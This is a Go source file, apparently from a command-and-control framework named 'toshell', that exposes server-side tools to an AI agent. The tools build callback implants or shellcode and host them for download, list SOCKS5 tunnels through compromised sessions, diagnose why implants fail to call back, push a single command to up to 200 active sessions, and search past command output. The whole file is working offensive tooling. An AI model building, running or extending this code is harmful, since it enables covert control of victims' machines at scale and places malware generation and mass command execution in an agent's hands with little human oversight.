package api

// Agent \u5de5\u5177\u7684\u65b0\u589e\u5b9e\u73b0\uff08v1.5.2 / AGENT-PLAN L1 \u7b2c\u4e00\u6279\uff09\u3002
//
// \u76ee\u6807\u662f\u628a"\u670d\u52a1\u7aef\u80fd\u505a\u3001\u4f46 AI \u505a\u4e0d\u5230"\u7684\u80fd\u529b\u8865\u4e0a\uff0c\u4f18\u5148\u9009\u4e09\u4e2a\u6295\u5165\u4ea7\u51fa\u6700\u9ad8\u7684\uff1a
//   - payload_build\uff1a\u4e00\u53e5\u8bdd\u51fa\u8f7d\u8377\uff08\u6700\u5927\u7684\u80fd\u529b\u7f3a\u53e3\uff09
//   - tunnel_list\uff1a\u770b\u6e05\u5f53\u524d\u4ee3\u7406\u5c5e\u4e8e\u54ea\u4e2a\u4f1a\u8bdd\u3001\u72b6\u6001\u5982\u4f55
//   - reachability_diag\uff1a\u201c\u4e3a\u4ec0\u4e48\u4e0d\u4e0a\u7ebf\u201d\u7684\u914d\u7f6e\u81ea\u68c0\uff08\u53ea\u8bfb\uff09
//
// \u7b49\u7ea7\uff1apayload_build \u4e3a danger\uff08\u4f1a\u7f16\u8bd1/\u5199\u78c1\u76d8\uff09\uff1b\u4e24\u4e2a diag \u7c7b\u4e3a read\u3002

import (
	"database/sql"
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"toshell/internal/common/types"
	"toshell/internal/server/builder"
	"toshell/internal/server/database"
	"toshell/internal/server/logging"
)

// toolBuildPayload \u628a\u8f7d\u8377\u6784\u5efa\u5305\u6210\u4e00\u6b21\u5de5\u5177\u8c03\u7528\uff1a\u53c2\u6570\u5c3d\u91cf\u5c11\uff0c\u9ed8\u8ba4\u503c\u63a5\u8fd1"\u80fd\u4e0a\u7ebf"\u3002
func (s *Server) toolBuildPayload(params map[string]string) (interface{}, error) {
	osName := strings.ToLower(strings.TrimSpace(params["os"]))
	if osName == "" {
		osName = "windows"
	}
	arch := strings.ToLower(strings.TrimSpace(params["arch"]))
	if arch == "" {
		arch = "amd64"
	}
	format := strings.ToLower(strings.TrimSpace(params["format"]))
	if format == "" {
		format = "exe"
	}
	profile := strings.ToLower(strings.TrimSpace(params["profile"]))
	if profile == "" {
		profile = "light"
	}
	protocol := strings.ToLower(strings.TrimSpace(params["protocol"]))
	if protocol == "" && s.cfg != nil {
		protocol = strings.ToLower(s.cfg.Listener.Protocol)
	}
	name := strings.TrimSpace(params["name"])
	if name == "" {
		name = fmt.Sprintf("agent-%d", time.Now().Unix()%100000)
	}
	// \u8f7d\u8377\u540d\u8d70\u4e0e HTTP \u5efa\u7f51\u5173\u76f8\u540c\u7684\u767d\u540d\u5355\uff0c\u907f\u514d\u628a\u8def\u5f84\u5e26\u8fdb\u78c1\u76d8\u8def\u5f84
	if _, err := safePayloadName(name); err != nil {
		return nil, err
	}

	serverURL := strings.TrimSpace(params["server_url"])
	if serverURL == "" && s.cfg != nil {
		host := strings.TrimSpace(s.cfg.Listener.PublicHost)
		if host == "" {
			host = "127.0.0.1"
		}
		scheme := "http"
		if s.cfg.Listener.TLSEnabled {
			scheme = "https"
		}
		if protocol == "tcp" {
			serverURL = fmt.Sprintf("%s:%d", host, s.cfg.Listener.Port)
		} else {
			serverURL = fmt.Sprintf("%s://%s:%d", scheme, host, s.cfg.Listener.Port)
		}
	}

	opts := builder.BuildOptions{
		Name:      name,
		OS:        osName,
		Arch:      arch,
		Format:    format,
		Protocol:  protocol,
		ServerURL: serverURL,
		Profile:   profile,
		Language:  "go",
	}
	res, err := s.builder.Build(opts)
	if err != nil {
		return nil, err
	}
	saveData := res.Binary
	if format == "shellcode" {
		saveData = []byte(res.ShellcodeHex)
	}

	implantDir := "./implants"
	if s.cfg != nil && strings.TrimSpace(s.cfg.Implant.OutputDir) != "" {
		implantDir = s.cfg.Implant.OutputDir
	}
	if err := os.MkdirAll(implantDir, 0o755); err != nil {
		return nil, err
	}
	buildID := fmt.Sprintf("build-%d", time.Now().UnixNano())
	filename := buildID
	if ext := payloadExt(format, osName); ext != "" {
		filename = buildID + "." + ext
	}
	if err := os.WriteFile(filepath.Join(implantDir, filename), saveData, 0o755); err != nil {
		return nil, err
	}

	imp := &database.StoredImplant{
		ID: buildID, Name: name, Format: format, OS: osName, Arch: arch,
		Protocol: protocol, ServerURL: serverURL, Size: int64(len(saveData)),
		SHA256: res.SHA256, Filename: filename, CreatedAt: time.Now().Unix(),
	}
	if db := database.Get(); db != nil {
		if cerr := db.CreateImplant(imp); cerr != nil && cerr != sql.ErrNoRows {
			logging.Warn("builder", "\u5de5\u5177\u5efa\u8f7d\u8377\u843d\u5e93\u5931\u8d25\uff08\u4ea7\u7269\u5df2\u5728\u78c1\u76d8\uff09\uff1a%v", cerr)
		}
	}

	out := map[string]interface{}{
		"id":         buildID,
		"name":       name,
		"format":     format,
		"os":         osName,
		"arch":       arch,
		"profile":    profile,
		"protocol":   protocol,
		"server_url": serverURL,
		"size":       len(saveData),
		"sha256":     res.SHA256,
		"download_url": payloadPanelURL(buildID),
	}
	if hosted := s.hostedPayloadURL(nil, imp); hosted != "" {
		out["hosted_url"] = hosted
	}
	return out, nil
}

// toolTunnelList \u5217\u51fa\u5f53\u524d\u6240\u6709\u4ee3\u7406\uff08\u542b\u5f52\u5c5e\u4f1a\u8bdd\u4e0e\u8fd0\u884c\u6001\uff09\u3002
func (s *Server) toolTunnelList(map[string]string) (interface{}, error) {
	runtime := map[string]interface{}{}
	s.socks5Mu.RLock()
	for id, srv := range s.socks5Servers {
		runtime[id] = srv
	}
	s.socks5Mu.RUnlock()

	type entry struct {
		SessionID string `json:"session_id"`
		Host      string `json:"session_host,omitempty"`
		User      string `json:"session_user,omitempty"`
		Alive     bool   `json:"session_alive"`
		Port      int    `json:"local_port"`
		Status    string `json:"status"`
		Remark    string `json:"remark,omitempty"`
	}
	out := make([]entry, 0, 8)
	if s.tunnelStore != nil {
		rows, err := s.tunnelStore.List()
		if err == nil {
			for _, r := range rows {
				e := entry{SessionID: r.ID, Port: r.LocalPort, Status: r.Status, Remark: r.Remark}
				if info, ierr := s.sessionMgr.GetSessionInfo(r.ID); ierr == nil && info != nil {
					e.Host, e.User = info.Hostname, info.Username
					e.Alive = true
				}
				out = append(out, e)
			}
		}
	}
	for id, srv := range runtime {
		dupe := false
		for _, e := range out {
			if e.SessionID == id {
				dupe = true
				break
			}
		}
		if dupe {
			continue
		}
		type portGetter interface{ GetPort() int }
		port := 0
		if pg, ok := srv.(portGetter); ok && pg != nil {
			port = pg.GetPort()
		}
		e := entry{SessionID: id, Port: port, Status: "running"}
		if info, ierr := s.sessionMgr.GetSessionInfo(id); ierr == nil && info != nil {
			e.Host, e.User, e.Alive = info.Hostname, info.Username, true
		}
		out = append(out, e)
	}
	return map[string]interface{}{"tunnels": out, "count": len(out)}, nil
}

// toolReachabilityDiag \u53ea\u8bfb\u81ea\u68c0\uff1a\u628a"\u4e3a\u4ec0\u4e48\u4e0d\u4e0a\u7ebf"\u7684\u5e38\u89c1\u914d\u7f6e\u9519\u4f4d\u76f4\u63a5\u5217\u51fa\u6765\u3002
func (s *Server) toolReachabilityDiag(map[string]string) (interface{}, error) {
	if s.cfg == nil {
		return nil, fmt.Errorf("\u670d\u52a1\u7aef\u914d\u7f6e\u4e0d\u53ef\u7528")
	}
	l := s.cfg.Listener
	kind, tlsOn, certFP := s.ListenerRuntime()

	findings := make([]string, 0, 8)
	ok := true
	add := func(bad bool, msg string) {
		if bad {
			ok = false
			findings = append(findings, msg)
		}
	}

	add(l.Port == 0, "\u76d1\u542c\u5668\u7aef\u53e3\u4e3a 0\uff1a\u8f7d\u8377\u65e0\u6cd5\u56de\u8fde\uff0c\u5148\u5728\u8bbe\u7f6e/\u914d\u7f6e\u91cc\u586b `listener.port`")
	add(strings.TrimSpace(l.PublicHost) == "", "\u672a\u914d `listener.public_host`\uff1a\u6784\u5efa\u51fa\u7684 server_url \u4f1a\u843d\u5230\u672c\u673a/\u56de\u73af\uff0c\u76ee\u6807\u673a\u56de\u4e0d\u6765")
	add(strings.ToLower(l.Protocol) == "http" && l.TLSEnabled && strings.TrimSpace(l.CertFile) == "",
		"`listener.protocol=http` \u4e14 `tls_enabled=true` \u4f46\u672a\u914d `cert_file`\uff1aTLS \u4e0d\u4f1a\u751f\u6548")
	add(kind == "tcp" && strings.HasPrefix(strings.ToLower(l.Protocol), "http"),
		fmt.Sprintf("\u914d\u7f6e\u534f\u8bae\u662f %s\uff0c\u4f46\u5b9e\u9645\u8dd1\u7684\u662f %s\uff1a\u8bf7\u91cd\u542f\u4f7f\u914d\u7f6e\u751f\u6548", l.Protocol, kind))
	if tlsOn && certFP == "" {
		findings = append(findings, "\u5df2\u5f00 TLS \u4f46\u672a\u8bfb\u5230\u8bc1\u4e66\u6587\u4ef6\uff1a\u68c0\u67e5 `cert_file` \u8def\u5f84\u4e0e\u6743\u9650")
	}

	return map[string]interface{}{
		"ok":           ok,
		"findings":     findings,
		"listener":     map[string]interface{}{"serving": kind, "tls": tlsOn, "cert_fingerprint": certFP, "port": l.Port, "protocol": l.Protocol, "public_host": l.PublicHost},
		"payload_host": map[string]interface{}{"enabled": l.PayloadHostEnabled, "port": l.PayloadHostPort, "prefix": l.PayloadHostPrefix},
	}, nil
}

// toolSessionsBulkCommand 一条命令下发到多个会话（v1.5.0 Agent 工具）。
//
// 参数：command（必填）、session_ids（逗号分隔）或 all=true。
// 上限 200个会话；逐项返回结果，单个会话失败不中断其它会话。
func (s *Server) toolSessionsBulkCommand(params map[string]string) (interface{}, error) {
	cmd := strings.TrimSpace(params["command"])
	if cmd == "" {
		return nil, fmt.Errorf("command 必填")
	}
	var targets []string
	if strings.EqualFold(params["all"], "true") {
		for _, sess := range s.sessionMgr.List() {
			if sess != nil && sess.Info != nil && sess.Info.Status == "active" {
				targets = append(targets, sess.Info.ID)
			}
		}
	} else {
		for _, raw := range strings.Split(params["session_ids"], ",") {
			if id := strings.TrimSpace(raw); id != "" {
				targets = append(targets, id)
			}
		}
	}
	if len(targets) == 0 {
		return nil, fmt.Errorf("没有目标会话（传 session_ids 或 all=true）")
	}
	if len(targets) > 200 {
		targets = targets[:200]
	}

	type res struct {
		SessionID string `json:"session_id"`
		Host      string `json:"host,omitempty"`
		OK        bool   `json:"ok"`
		TaskID    uint64 `json:"task_id,omitempty"`
		Error     string `json:"error,omitempty"`
	}
	out := make([]res, 0, len(targets))
	succeeded := 0
	for _, sid := range targets {
		r := res{SessionID: sid}
		if info, err := s.sessionMgr.GetSessionInfo(sid); err == nil && info != nil {
			r.Host = info.Hostname
		}
		task, err := s.taskMgr.CreateCommand(sid, cmd, nil, 120)
		if err != nil {
			r.Error = err.Error()
			out = append(out, r)
			continue
		}
		r.OK, r.TaskID = true, task.ID
		succeeded++
		if s.listener != nil {
			if perr := s.listener.PushTask(sid, task); perr != nil {
				r.Error = "任务已建，推送失败：" + perr.Error()
			}
		}
		out = append(out, r)
	}
	return map[string]interface{}{
		"command": cmd, "total": len(out), "succeeded": succeeded, "results": out,
	}, nil
}

// toolTaskHistory 按会话/关键字回查历史任务（只读，证据链的基础）。
func (s *Server) toolTaskHistory(params map[string]string) (interface{}, error) {
	limit := 20
	if v := strings.TrimSpace(params["limit"]); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			limit = n
		}
	}
	if limit > 200 {
		limit = 200
	}
	keyword := strings.ToLower(strings.TrimSpace(params["keyword"]))
	sid := strings.TrimSpace(params["session_id"])

	var all []*types.TaskInfo
	if sid != "" {
		all = s.taskMgr.ListBySession(sid)
	} else {
		all = s.taskMgr.ListAll()
	}

	type row struct {
		ID        uint64 `json:"task_id"`
		SessionID string `json:"session_id"`
		Type      string `json:"task_type"`
		Command   string `json:"command,omitempty"`
		Status    string `json:"status"`
		ExitCode  int32  `json:"exit_code"`
		Output    string `json:"output,omitempty"`
		CreatedAt string `json:"created_at,omitempty"`
	}
	out := make([]row, 0, limit)
	for i := len(all) - 1; i >= 0 && len(out) < limit; i-- {
		t := all[i]
		if t == nil {
			continue
		}
		if keyword != "" {
			hay := strings.ToLower(t.Command + " " + t.Output + " " + t.TaskType)
			if !strings.Contains(hay, keyword) {
				continue
			}
		}
		created := ""
		if !t.CreatedAt.IsZero() {
			created = t.CreatedAt.Format(time.RFC3339)
		}
		out = append(out, row{
			ID: t.ID, SessionID: t.SessionID, Type: t.TaskType, Command: t.Command,
			Status: t.Status, ExitCode: t.ExitCode, Output: summarizeOutput(t.Output, 300), CreatedAt: created,
		})
	}
	return map[string]interface{}{
		"tasks": out, "count": len(out),
		"note": "output 是每条任务的前 300 字符摘要；完整内容用 task_result/task_wait 或 result_read 回读",
	}, nil
}
